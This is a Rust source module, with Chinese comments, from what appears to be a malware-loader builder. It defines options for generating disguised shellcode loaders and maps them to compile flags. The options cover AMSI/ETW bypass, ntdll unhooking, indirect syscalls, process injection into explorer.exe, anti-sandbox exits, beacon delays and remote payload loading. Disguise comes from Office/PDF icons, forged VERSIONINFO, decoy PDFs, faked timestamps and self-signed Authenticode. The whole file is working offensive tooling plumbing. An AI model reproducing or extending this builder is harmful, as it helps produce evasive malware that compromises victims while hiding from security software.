//! builder —— 构建器核心模块集合。
//!
//! 原先所有逻辑堆在一个 2000 行的 `main.rs` 里，改一处要翻很久，
//! 而且没法对单个环节写单元测试。这里按职责切分：
//!
//! | 子模块 | 职责 |
//! |---|---|
//! | [`tools`] | 外部工具探测（PATH + 平台常见目录） |
//! | [`platform`] | 平台差异抽象：配置目录 / PATH / 图片转 ICO / 依赖安装 |
//! | [`rng`] | 有状态 PRNG（支持 `MACLOADER_SEED` 复现） |
//! | [`hash`] | 无依赖 SHA-256 / HMAC / 外置载荷封装 |
//! | [`encode`] | payload 的各种 C 源码形态：UUID / Base64 / Base32 / 分块 |
//! | [`resource`] | 图标库、ico 转换、VERSIONINFO / manifest / 诱饵资源对象 |
//! | [`pe`] | PE 头解析、时间戳伪造、CheckSum 归零、文件时间 |
//! | [`sign`] | Authenticode 自签名证书、签名与回读校验 |
//! | [`payload`] | payload 文本/二进制解析 |
//! | [`convert`] | `msf:` / `donut:` 载荷转换规格 |
//! | [`generate`] | 主生成流程（串起来上面所有环节） |
//! | [`emit`] | 非 EXE 形态：DLL / HTA 外壳 |
//! | [`verify`] | 产物动态验证（wine / native / command） |
//! | [`trace`] | 阶段追踪（JSONL + summary） |
//! | [`experiments`] | 构建/验证历史与分组统计 |
//! | [`config`] | 应用级配置中心（TOML + schema 迁移） |
//! | [`profile`] | 配置持久化（保存/加载/上次配置） |
//! | [`registry`] | 模块能力描述表（仅描述，不做调度） |
//! | [`secure_fs`] | 私有目录 / 0600 文件 / 原子写 / 敏感字段脱敏 |
//! | [`temp`] | 临时工作区 RAII + 陈旧目录清理 |
//! | [`error`] | 结构化错误类型 |

pub mod config;
pub mod convert;
pub mod emit;
pub mod encode;
pub mod error;
pub mod experiments;
pub mod generate;
pub mod hash;
pub mod payload;
pub mod pe;
pub mod platform;
pub mod profile;
pub mod registry;
pub mod resource;
pub mod rng;
pub mod secure_fs;
pub mod sign;
pub mod stealth;
pub mod temp;
pub mod tools;
pub mod trace;
pub mod verify;

use serde::{Deserialize, Serialize};

/// 内置加载器源码（与本工程 `assets/loader.cpp` 同源）
pub const LOADER_SRC: &str = include_str!("../../assets/loader.cpp");

/// 图标库（来自 MaLoader/static，编译期嵌入二进制）
pub const LIB_ICONS: &[(&str, &[u8])] = &[
    ("excel", include_bytes!("../../icons/library/excel.ico")),
    ("notepad", include_bytes!("../../icons/library/notepad.ico")),
    ("pdf-2", include_bytes!("../../icons/library/pdf-2.ico")),
    ("pdf-3", include_bytes!("../../icons/library/pdf-3.ico")),
    ("pdf", include_bytes!("../../icons/library/pdf.ico")),
    ("ppt", include_bytes!("../../icons/library/ppt.ico")),
    ("word", include_bytes!("../../icons/library/word.ico")),
];

/// 当前版本号：与 `tauri.conf.json` 的 app.version 保持一致，
/// 在「关于」页与环境自检里显示。
pub const APP_VERSION: &str = env!("CARGO_PKG_VERSION");

/* ============================ 生成选项 ============================ */

#[derive(Deserialize, Clone, Serialize)]
pub struct GenOpts {
    #[serde(default)]
    pub payload: String,
    #[serde(default)]
    pub out_dir: String,
    #[serde(default)]
    pub out_name: String,
    #[serde(default = "d_arch")]
    pub arch: String,
    #[serde(default = "d_enc")]
    pub encoding: String, // auto | uuid | b64 | b32 | chunk | chunk_r | raw
    #[serde(default = "d_true")]
    pub obfuscate: bool, // 编译期代码随机化
    #[serde(default = "d_mode")]
    pub mode: String,
    #[serde(default)]
    pub console: bool,
    #[serde(default)]
    pub xor_key: Option<u32>,
    #[serde(default = "d_load")]
    pub load_mode: String, // embed | remote
    #[serde(default)]
    pub remote_url: String,
    #[serde(default = "d_time")]
    pub time_mode: String, // none | custom | random
    #[serde(default = "d_timeval")]
    pub time_value: String,
    #[serde(default)]
    pub harden: Vec<String>, // unhook | etw | indirect | stomp | diskssn
    #[serde(default)]
    pub stomp_dll: String,
    #[serde(default = "d_true")]
    pub show_errors: bool,
    #[serde(default = "d_icon")]
    pub icon: String, // "" = 不挂 | "lib:<name>" | 任意 .ico/.png/.jpg 路径
    #[serde(default = "d_true")]
    pub res_full: bool, // 资源伪装：同时写入 VERSIONINFO + RT_MANIFEST
    #[serde(default)]
    pub decoy: String, // 诱饵 PDF 路径；非空则启用 PDF 伪装模式
    #[serde(default = "d_true")]
    pub sign: bool, // Authenticode 自签名（默认开）
    #[serde(default = "d_tsa")]
    pub tsa_url: String,
    // 空串 = 未指定 → 生成时按图标预设自动推导（见 resource::resolve_subject），
    // 以保证签名者与 VERSIONINFO 的 CompanyName 一致。
    #[serde(default)]
    pub cert_subject: String,
    #[serde(default = "d_prot")]
    pub protect: String, // rx（默认）| rwx | auto
    #[serde(default)]
    pub anti_strict: bool, // 反分析遇可疑环境时退出（而非仅记录）

    /* ---------- v1.4 新增：资源预设 / 输出形态 / 加密 / 注入 / 证书 ---------- */
    /// 资源元数据预设：adobe | office | chrome | notepad | edge | ""（按图标推导）
    #[serde(default)]
    pub preset: String,
    /// manifest 提权级别：asInvoker | requireAdministrator | ""
    #[serde(default)]
    pub manifest: String,
    /// exe（默认）| dll | hta
    #[serde(default = "d_emit")]
    pub emit: String,
    /// xor（默认）| chacha20
    #[serde(default = "d_cipher")]
    pub cipher: String,
    /// none（默认）| remote | apc | earlybird
    #[serde(default = "d_inject")]
    pub inject: String,
    /// 注入目标进程（remote 用），默认 explorer.exe
    #[serde(default)]
    pub inject_target: String,
    /// 外部签名证书 .pfx/.p12；非空时不再自签名
    #[serde(default)]
    pub pfx: String,
    #[serde(default)]
    pub pfx_pass: String,
    /// 签名摘要算法：sha256（默认）| sha1
    #[serde(default = "d_sign_alg")]
    pub sign_alg: String,
    /* ---------- 动态验证（生成后可立即实测） ---------- */
    #[serde(default)]
    pub verify_backend: String,
    #[serde(default)]
    pub verify_cmd: String,
    #[serde(default = "d_verify_timeout")]
    pub verify_timeout: u64,

    /* ---------- v1.5 新增：运行追踪与环境检测 ---------- */
    /// 是否把运行追踪落盘为 JSONL（默认关，避免改变既有产物体积/日志量）
    #[serde(default)]
    pub trace: bool,

    /* ---------- v1.5：投放门禁（运行前置守卫） ---------- */
    /// 守卫文件路径。相对路径按「exe 所在目录」解析；空 = 关闭。
    /// require 模式：文件必须存在才执行；forbid 模式：文件存在则不执行。
    #[serde(default)]
    pub guard_file: String,
    /// require（默认）| forbid
    #[serde(default = "d_guard_mode")]
    pub guard_mode: String,

    /* ---------- v1.6：反沙箱 / 分离加载 / 远程加载增强 ---------- */
    /// 反分析动作：off | exit | weighted | delay-exit
    /// off=仅记录(旧行为), exit=命中即退, weighted=加权评分达阈值才退,
    /// delay-exit=加权达标后延迟再退（打断开机与执行的时序关联）。
    #[serde(default = "d_anti_action")]
    pub anti_action: String,
    /// weighted/delay-exit 的命中分数阈值（0-100，默认 60）
    #[serde(default = "d_anti_threshold")]
    pub anti_threshold: u32,
    /// 分离加载（load_mode=local）时外置 payload 的相对路径
    #[serde(default)]
    pub local_path: String,
    /// 远程/本地载荷 HMAC-SHA256 完整性校验（默认开，防止载荷被篡改）
    #[serde(default = "d_true")]
    pub payload_hmac: bool,
    /// 首连前 beacon 延迟毫秒（默认 0；建议沙箱对抗时 30000-180000）
    #[serde(default = "d_beacon_delay")]
    pub beacon_delay_ms: u32,
}

impl Default for GenOpts {
    /// 与 serde 的默认值逐字段对齐。
    ///
    /// 不能用 `#[derive(Default)]`：它会把 `arch` 变成空串、`obfuscate` 变成 false、
    /// `verify_timeout` 变成 0 —— 而 `{}` 反序列化出来的却是 x64/chunk/true/30000。
    /// 两套默认值一旦漂移，测试里写 `..Default::default()` 就会静默构建出非法配置，
    /// 所以这里手写一份，并用 `default_matches_serde` 测试钉住两者一致。
    fn default() -> Self {
        Self {
            payload: String::new(),
            out_dir: String::new(),
            out_name: String::new(),
            arch: d_arch(),
            encoding: d_enc(),
            obfuscate: d_true(),
            mode: d_mode(),
            console: false,
            xor_key: None,
            load_mode: d_load(),
            remote_url: String::new(),
            time_mode: d_time(),
            time_value: d_timeval(),
            harden: Vec::new(),
            stomp_dll: String::new(),
            show_errors: d_true(),
            icon: d_icon(),
            res_full: d_true(),
            decoy: String::new(),
            sign: d_true(),
            tsa_url: d_tsa(),
            cert_subject: String::new(),
            protect: d_prot(),
            anti_strict: false,
            preset: String::new(),
            manifest: String::new(),
            emit: d_emit(),
            cipher: d_cipher(),
            inject: d_inject(),
            inject_target: String::new(),
            pfx: String::new(),
            pfx_pass: String::new(),
            sign_alg: d_sign_alg(),
            verify_backend: String::new(),
            verify_cmd: String::new(),
            verify_timeout: d_verify_timeout(),
            trace: false,
            guard_file: String::new(),
            guard_mode: d_guard_mode(),
            anti_action: d_anti_action(),
            anti_threshold: d_anti_threshold(),
            local_path: String::new(),
            payload_hmac: d_true(),
            beacon_delay_ms: d_beacon_delay(),
        }
    }
}

pub fn d_arch() -> String {
    "x64".into()
}
pub fn d_enc() -> String {
    "chunk".into()
}
pub fn d_mode() -> String {
    "direct".into()
}
pub fn d_load() -> String {
    "embed".into()
}
pub fn d_time() -> String {
    "random".into()
}
pub fn d_timeval() -> String {
    "2024-11-15T08:30".into()
}
pub fn d_true() -> bool {
    true
}
pub fn d_icon() -> String {
    "lib:notepad".into()
}
pub fn d_tsa() -> String {
    "http://tsa.wotrus.com".into()
}
pub fn d_prot() -> String {
    "rx".into()
}
pub fn d_emit() -> String {
    "exe".into()
}
pub fn d_cipher() -> String {
    "xor".into()
}
pub fn d_inject() -> String {
    "none".into()
}
pub fn d_sign_alg() -> String {
    "sha256".into()
}
pub fn d_verify_timeout() -> u64 {
    30_000
}
pub fn d_guard_mode() -> String {
    "require".into()
}
pub fn d_anti_action() -> String {
    "off".into()
}
pub fn d_anti_threshold() -> u32 {
    60
}
pub fn d_beacon_delay() -> u32 {
    0
}

/* ============================ 返回值 ============================ */

#[derive(Serialize, Clone, Default)]
pub struct GenResult {
    pub ok: bool,
    pub log: String,
    pub output: String,
    pub size: u64,
    pub uuid_count: usize,
    pub key: u8,
    pub payload_file: String,
    pub time_ts: u32,
    /// 产物 sha256，便于横向比对变体
    pub sha256: String,
    /// payload 原文 sha256（脱敏前），用于确认两次构建喂的是同一份数据
    pub payload_sha256: String,
    /// 失败时的结构化错误（成功为 None；旧字段 log 保持不变）
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub error: Option<crate::builder::error::AppError>,
    /// 运行追踪摘要（阶段与耗时）；未启用追踪时为 None
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub summary: Option<crate::builder::trace::RunSummary>,
}

#[derive(Serialize)]
pub struct EnvInfo {
    pub x64: String,
    pub x86: String,
    pub windres: String,
    pub openssl: String,
    pub osslsigncode: String,
    pub brew: String,
}

#[derive(Serialize)]
pub struct FileItem {
    pub name: String,
    pub path: String,
    pub size: u64,
    pub mtime: u64,
}

/* ============================ 合法取值 ============================ */
/* CLI、GUI 与配置方案三处都要校验，集中放在这里避免各自漂移。 */

pub const ARCH_VALUES: &[&str] = &["x64", "x86"];
pub const ENC_VALUES: &[&str] = &["auto", "uuid", "b64", "b32", "chunk", "chunk_r", "raw"];
pub const MODE_VALUES: &[&str] = &["direct", "fiber", "callback", "auto"];
pub const LOAD_VALUES: &[&str] = &["embed", "remote", "local"];
pub const TIME_VALUES: &[&str] = &["none", "custom", "random"];
pub const PROT_VALUES: &[&str] = &["rx", "rwx", "auto"];
// diskssn: 内存 ntdll 被 hook 时改从磁盘干净副本解析 SSN。
// 注意：与 unhook/etw/indirect/stomp 一样，实测在 360 环境下有触发风险，
// 保持默认关闭（需显式 --harden diskssn 才启用）。
pub const HARDEN_VALUES: &[&str] = &[
    "unhook", "etw", "indirect", "stomp", "diskssn", "etwti", "amsi",
    /* v1.6：硬件断点式 AMSI/ETW（不写代码字节，改用 DR 寄存器） */
    "amsi_hwbp", "etw_hwbp",
    /* v1.6：反沙箱扩展（用户名/磁盘/时钟/注册表/鼠标） */
    "antiext",
];
pub const EMIT_VALUES: &[&str] = &["exe", "dll", "hta"];
pub const CIPHER_VALUES: &[&str] = &["xor", "chacha20"];
pub const INJECT_VALUES: &[&str] = &["none", "remote", "apc", "earlybird", "section"];
pub const SIGN_ALG_VALUES: &[&str] = &["sha256", "sha1"];
pub const MANIFEST_VALUES: &[&str] = &["", "asInvoker", "requireAdministrator"];
/// 投放门禁模式：require = 文件必须存在；forbid = 文件存在则不执行（沙箱标记文件）
pub const GUARD_MODE_VALUES: &[&str] = &["require", "forbid"];
/// 反分析动作：off/exit/weighted/delay-exit
pub const ANTI_ACTION_VALUES: &[&str] = &["off", "exit", "weighted", "delay-exit"];
pub const PRESET_VALUES: &[&str] = &[
    "", "adobe", "office", "chrome", "edge", "notepad", "7zip", "vscode",
];

/// 校验所有枚举字段。返回第一个非法项的可读描述。
pub fn validate(opts: &GenOpts) -> Result<(), String> {
    let all = [
        ("arch", &opts.arch, ARCH_VALUES),
        ("encoding", &opts.encoding, ENC_VALUES),
        ("mode", &opts.mode, MODE_VALUES),
        ("load_mode", &opts.load_mode, LOAD_VALUES),
        ("time_mode", &opts.time_mode, TIME_VALUES),
        ("protect", &opts.protect, PROT_VALUES),
        ("emit", &opts.emit, EMIT_VALUES),
        ("cipher", &opts.cipher, CIPHER_VALUES),
        ("inject", &opts.inject, INJECT_VALUES),
        ("sign_alg", &opts.sign_alg, SIGN_ALG_VALUES),
        ("preset", &opts.preset, PRESET_VALUES),
        ("manifest", &opts.manifest, MANIFEST_VALUES),
        ("guard_mode", &opts.guard_mode, GUARD_MODE_VALUES),
        ("anti_action", &opts.anti_action, ANTI_ACTION_VALUES),
    ];
    for (f, v, allowed) in all {
        // 新增字段允许空串（= 用默认值），保证旧配置方案/测试字面量仍能通过。
        if v.is_empty() && matches!(f, "emit" | "cipher" | "inject" | "sign_alg" | "anti_action") {
            continue;
        }
        if !allowed.iter().any(|a| a == v) {
            return Err(format!("{f} 的值无效: {v} (允许: {})", allowed.join("|")));
        }
    }
    for h in &opts.harden {
        if !HARDEN_VALUES.iter().any(|a| a == h) {
            return Err(format!(
                "harden 的值无效: {h} (允许: {})",
                HARDEN_VALUES.join("|")
            ));
        }
    }
    if opts.anti_threshold > 100 {
        return Err(format!("anti_threshold 必须在 0-100: {}", opts.anti_threshold));
    }
    if opts.beacon_delay_ms > 3_600_000 {
        return Err(format!(
            "beacon_delay_ms 超过上限 3600000（1 小时）: {}",
            opts.beacon_delay_ms
        ));
    }
    if opts.load_mode == "local" && opts.local_path.trim().is_empty() {
        return Err("分离加载(local)模式必须填写外置载荷路径 local_path".into());
    }
    // section 映射注入依赖 x64 的 syscall stub；x86 没有等价实现，
    // 静默回退成 remote 会让用户以为用的是更隐蔽的那条路。
    if opts.inject == "section" && opts.arch != "x64" {
        return Err("inject=section 仅支持 arch=x64（x86 无 syscall stub 实现）".into());
    }
    // 免杀增强全部实现在 loader.cpp 的 `#ifdef _WIN64` 内（直接系统调用、
    // 磁盘 ntdll 还原、HWBP 都需要 x64 上下文）。arch=x86 时这些宏会被
    // 静默忽略 —— 用户以为开了十项加固，实际一项没生效。宁可拒绝。
    if opts.arch != "x64" && !opts.harden.is_empty() {
        return Err(format!(
            "arch={} 不支持免杀增强（{} 全部依赖 x64 直接系统调用实现，x86 下会被静默忽略）。\
             请改用 arch=x64 或清空 harden",
            opts.arch,
            opts.harden.join("+")
        ));
    }
    Ok(())
}

/// Validate a user-supplied output filename before joining it to a directory.
///
/// `Path::join` accepts path separators and absolute paths, so validating only
/// the directory is not enough to keep generated files inside the selected
/// output folder.
pub fn validate_output_file_name(name: &str) -> Result<(), String> {
    let name = name.trim();
    if name.is_empty() {
        return Err("输出文件名不能为空".into());
    }
    if name == "." || name == ".." || name.contains('/') || name.contains('\\') {
        return Err("输出文件名不能包含路径分隔符或指向父目录".into());
    }
    if name.chars().any(char::is_control) {
        return Err("输出文件名不能包含控制字符".into());
    }
    Ok(())
}

/// 生成 ChaCha20 的 32 字节密钥 + 12 字节 nonce（走 thread-local PRNG）。
///
/// generate.rs 与 emit.rs 共用。此前两处各自手写同一份实现。
pub fn chacha_meta() -> ([u8; 32], [u8; 12]) {
    use crate::builder::rng::rand_byte;
    let mut k = [0u8; 32];
    let mut n = [0u8; 12];
    for b in k.iter_mut() {
        *b = rand_byte();
    }
    for b in n.iter_mut() {
        *b = rand_byte();
    }
    (k, n)
}

/// 把 GenOpts 里与 loader.cpp 编译宏对应的开关收集成 g++ `-D` 参数。
///
/// generate.rs（EXE）与 emit.rs（DLL）共用。此前两处各自硬编码同一份映射，
/// 新增 harden/protect/mode/inject 时漏改一处就会出现「EXE 有该功能、DLL 没有」
/// 且没有任何报错 —— 本函数是消除这个漂移的唯一事实源。
///
/// 注意：`-DPAYLOAD_HMAC` 也在这里统一处理，两个调用方都会得到正确行为。
pub fn collect_loader_macros(opts: &GenOpts) -> Vec<String> {
    let mut v: Vec<String> = Vec::new();

    // 执行方式
    match opts.mode.as_str() {
        "fiber" => v.push("-DMODE_FIBER".into()),
        "callback" => v.push("-DMODE_CALLBACK".into()),
        "auto" => v.push("-DMODE_AUTO".into()),
        _ => v.push("-DMODE_DIRECT".into()),
    }
    // 内存保护
    match opts.protect.as_str() {
        "rwx" => v.push("-DPROT_RWX".into()),
        "auto" => v.push("-DPROT_AUTO".into()),
        _ => {}
    }
    // 免杀增强
    for h in &opts.harden {
        match h.as_str() {
            "unhook" => v.push("-DHARDEN_UNHOOK".into()),
            "etw" => v.push("-DHARDEN_ETW".into()),
            "indirect" => v.push("-DHARDEN_INDIRECT".into()),
            "diskssn" => v.push("-DHARDEN_DISKSSN".into()),
            "stomp" => v.push("-DHARDEN_STOMP".into()),
            "etwti" => v.push("-DHARDEN_ETWTI".into()),
            "amsi" => v.push("-DHARDEN_AMSI".into()),
            _ => {}
        }
    }
    // 注入
    match opts.inject.as_str() {
        "remote" => v.push("-DINJECT_REMOTE".into()),
        "apc" => v.push("-DINJECT_APC".into()),
        "earlybird" => v.push("-DINJECT_EARLYBIRD".into()),
        // section 映射注入：payload 以 PAGE_EXECUTE_READ 直接映射进目标进程，
        // 不出现 WriteProcessMemory / CreateRemoteThread（x64 only，见 validate）
        "section" => v.push("-DINJECT_SECTION".into()),
        _ => {}
    }
    // 载荷加密
    if opts.cipher == "chacha20" {
        v.push("-DENC_CHACHA".into());
    }
    // 载荷 HMAC 完整性
    if opts.payload_hmac {
        v.push("-DPAYLOAD_HMAC".into());
    }
    // 反分析动作
    let action = if opts.anti_action.trim().is_empty() {
        if opts.anti_strict { "exit" } else { "off" }
    } else {
        opts.anti_action.trim()
    };
    let av = match action {
        "exit" => 1,
        "weighted" => 2,
        "delay-exit" => 3,
        _ => 0,
    };
    if av > 0 {
        v.push(format!("-DANTI_STRICT_DEFAULT={av}"));
        if av >= 2 {
            v.push(format!("-DANTI_THRESHOLD={}", opts.anti_threshold));
        }
    }
    // 诱饵文档（仅影响资源，宏开关在 loader 里）
    if !opts.decoy.trim().is_empty() {
        v.push("-DDECOY_PDF".into());
    }

    /* ---------- v1.6 隐蔽性增强 ---------- */
    // 字符串去明文：源码级哈希常量 + 混淆宽字符串表。
    // 与 `--no-obf` 共用开关 —— 关掉代码随机化时也关掉字符串混淆，
    // 便于排查"到底是哪一项改动导致行为变化"。
    if opts.obfuscate {
        v.push("-DSTROB".into());
    }
    // 硬件断点式 AMSI / ETW：不写代码字节，改用 DR0/DR1 + VEH。
    for h in &opts.harden {
        match h.as_str() {
            "amsi_hwbp" => v.push("-DHARDEN_AMSI_HWBP".into()),
            "etw_hwbp" => v.push("-DHARDEN_ETW_HWBP".into()),
            "antiext" => v.push("-DANTI_EXT".into()),
            _ => {}
        }
    }
    // 执行前抖动区间随机化：同种子仍可复现，但换种子即换时序特征。
    {
        use crate::builder::rng::rand_u64;
        let base = 200 + (rand_u64() % 400); // 200..599 ms
        let span = 400 + (rand_u64() % 900); // 400..1299 ms
        v.push(format!("-DJITTER_BASE={base}"));
        v.push(format!("-DJITTER_SPAN={span}"));
        if !opts.harden.is_empty() {
            // 反分析"延迟退出"的等待时长也抖动
            let d = 3000 + (rand_u64() % 6000);
            v.push(format!("-DANTI_EXIT_DELAY={d}"));
        }
    }
    v
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn defaults_are_valid() {
        // Default + 兜底默认值混出来的配置必须能通过校验，
        // 否则 GUI 首次打开就可能拿到非法组合。
        let mut o = GenOpts::default();
        o.arch = d_arch();
        o.encoding = d_enc();
        o.mode = d_mode();
        o.load_mode = d_load();
        o.time_mode = d_time();
        o.protect = d_prot();
        validate(&o).expect("默认配置必须合法");
    }

    #[test]
    fn rejects_bad_enum() {
        let mut o = GenOpts::default();
        o.arch = "arm64".into();
        o.encoding = d_enc();
        o.mode = d_mode();
        o.load_mode = d_load();
        o.time_mode = d_time();
        o.protect = d_prot();
        let e = validate(&o).expect_err("非法 arch 必须被拒");
        assert!(e.contains("arch"), "{e}");
    }

    #[test]
    fn rejects_harden_on_x86() {
        // 免杀项全部实现于 loader.cpp 的 `#ifdef _WIN64` 内：arch=x86 时
        // 这些宏会被静默忽略。宁可拒绝，也不能让用户以为开了十项加固。
        let mut o = GenOpts {
            arch: "x86".into(),
            harden: vec!["amsi".into()],
            ..GenOpts::default()
        };
        let e = validate(&o).expect_err("x86 + harden 必须被拒");
        assert!(e.contains("x86"), "{e}");
        // 不带 harden 的 x86 仍然合法
        o.harden.clear();
        validate(&o).expect("x86 无增强时应通过");
    }

    #[test]
    fn rejects_section_inject_on_x86() {
        let o = GenOpts {
            arch: "x86".into(),
            inject: "section".into(),
            ..GenOpts::default()
        };
        assert!(validate(&o).is_err());
    }

    #[test]
    fn rejects_bad_guard_mode() {
        let mut o = GenOpts::default();
        o.guard_mode = "sometimes".into();
        let e = validate(&o).expect_err("非法 guard_mode 必须被拒");
        assert!(e.contains("guard_mode"), "{e}");
    }

    #[test]
    fn guard_defaults_to_require_and_disabled() {
        let o = GenOpts::default();
        assert_eq!(o.guard_mode, "require");
        assert!(o.guard_file.is_empty(), "默认不启用门禁");
        validate(&o).expect("默认配置必须合法");
    }

    #[test]
    fn output_file_name_rejects_path_escapes() {
        for name in ["../escape.exe", "dir/escape.exe", "dir\\escape.exe", "/tmp/escape.exe", ".", "..", ""] {
            assert!(
                validate_output_file_name(name).is_err(),
                "应拒绝输出文件名: {name:?}"
            );
        }
    }

    #[test]
    fn output_file_name_accepts_regular_names() {
        for name in ["loader.exe", "报告.exe", "shell.php", "a-b_c.ico"] {
            validate_output_file_name(name).expect("普通文件名应通过校验");
        }
    }

    #[test]
    fn icon_library_names_are_unique() {
        let mut seen = Vec::new();
        for (n, b) in LIB_ICONS {
            assert!(!seen.contains(n), "重复图标名: {n}");
            seen.push(*n);
            assert!(b.len() > 64, "图标 {n} 体积异常: {} bytes", b.len());
        }
    }
}

#[cfg(test)]
mod default_tests {
    use super::GenOpts;

    /// `GenOpts::default()` 必须与 `{}` 反序列化的结果逐字段一致。
    /// 加了新字段却忘了补 Default，这条会立刻红。
    #[test]
    fn default_matches_serde() {
        let from_json: GenOpts = serde_json::from_str("{}").expect("空对象应能反序列化");
        let manual = GenOpts::default();
        assert_eq!(
            serde_json::to_value(&from_json).unwrap(),
            serde_json::to_value(&manual).unwrap(),
            "Default 与 serde 默认值漂移"
        );
    }
}
